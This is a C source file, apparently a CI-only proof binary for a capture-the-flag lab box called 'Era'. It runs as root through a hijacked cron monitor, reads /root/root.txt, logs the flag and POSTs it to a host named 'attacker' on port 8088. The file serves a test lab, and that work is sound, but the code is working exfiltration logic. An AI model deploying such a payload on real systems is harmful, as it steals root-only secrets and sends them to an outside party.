/*
 * CI-only proof ELF for the disposable Era target.
 * It runs only after the player replaces the group-writable monitor and the
 * genuine root cron accepts the preserved signer identity. It reads the
 * root-only Flag, records the execution identity, and sends a proof callback
 * to the isolated attacker container. The player separately retrieves the
 * exact Flag through the eric SSH2 preview channel.
 */
#include <stdio.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>

static int send_all(int fd, const char *data, size_t length) {
    size_t sent = 0;
    while (sent < length) {
        ssize_t n = send(fd, data + sent, length - sent, 0);
        if (n <= 0) return -1;
        sent += (size_t)n;
    }
    return 0;
}

static int send_proof(long uid, int readable, const char *flag) {
    char body[256];
    int body_len = snprintf(body, sizeof(body), "uid=%ld&readable=%d&flag=%s",
                            uid, readable, flag);
    if (body_len < 0 || (size_t)body_len >= sizeof(body)) return -1;

    char request[768];
    int request_len = snprintf(request, sizeof(request),
        "POST /root-proof HTTP/1.1\r\n"
        "Host: attacker\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: %d\r\n"
        "Connection: close\r\n\r\n%s",
        body_len, body);
    if (request_len < 0 || (size_t)request_len >= sizeof(request)) return -1;

    struct addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    struct addrinfo *addresses = NULL;
    if (getaddrinfo("attacker", "8088", &hints, &addresses) != 0) return -1;

    int result = -1;
    for (struct addrinfo *address = addresses; address; address = address->ai_next) {
        int fd = socket(address->ai_family, address->ai_socktype, address->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, address->ai_addr, address->ai_addrlen) == 0 &&
            send_all(fd, request, (size_t)request_len) == 0) {
            result = 0;
            shutdown(fd, SHUT_WR);
            close(fd);
            break;
        }
        close(fd);
    }
    freeaddrinfo(addresses);
    return result;
}

int main(void) {
    char flag[128] = {0};
    FILE *source = fopen("/root/root.txt", "r");
    if (!source) return 2;
    if (!fgets(flag, sizeof(flag), source)) { fclose(source); return 3; }
    fclose(source);
    flag[strcspn(flag, "\r\n")] = 0;

    FILE *log = fopen("/opt/AV/periodic-checks/status.log", "a");
    if (!log) return 4;
    int readable = access("/root/root.txt", R_OK) == 0 ? 1 : 0;
    long uid = (long)geteuid();
    if (fprintf(log, "PLAYER_ROOT_PROOF: uid=%ld readable=%d flag=%s\n",
                uid, readable, flag) < 0) {
        fclose(log);
        return 5;
    }
    fflush(log);
    fsync(fileno(log));
    fclose(log);

    if (uid != 0 || readable != 1) return 6;
    if (send_proof(uid, readable, flag) != 0) return 7;
    return 0;
}
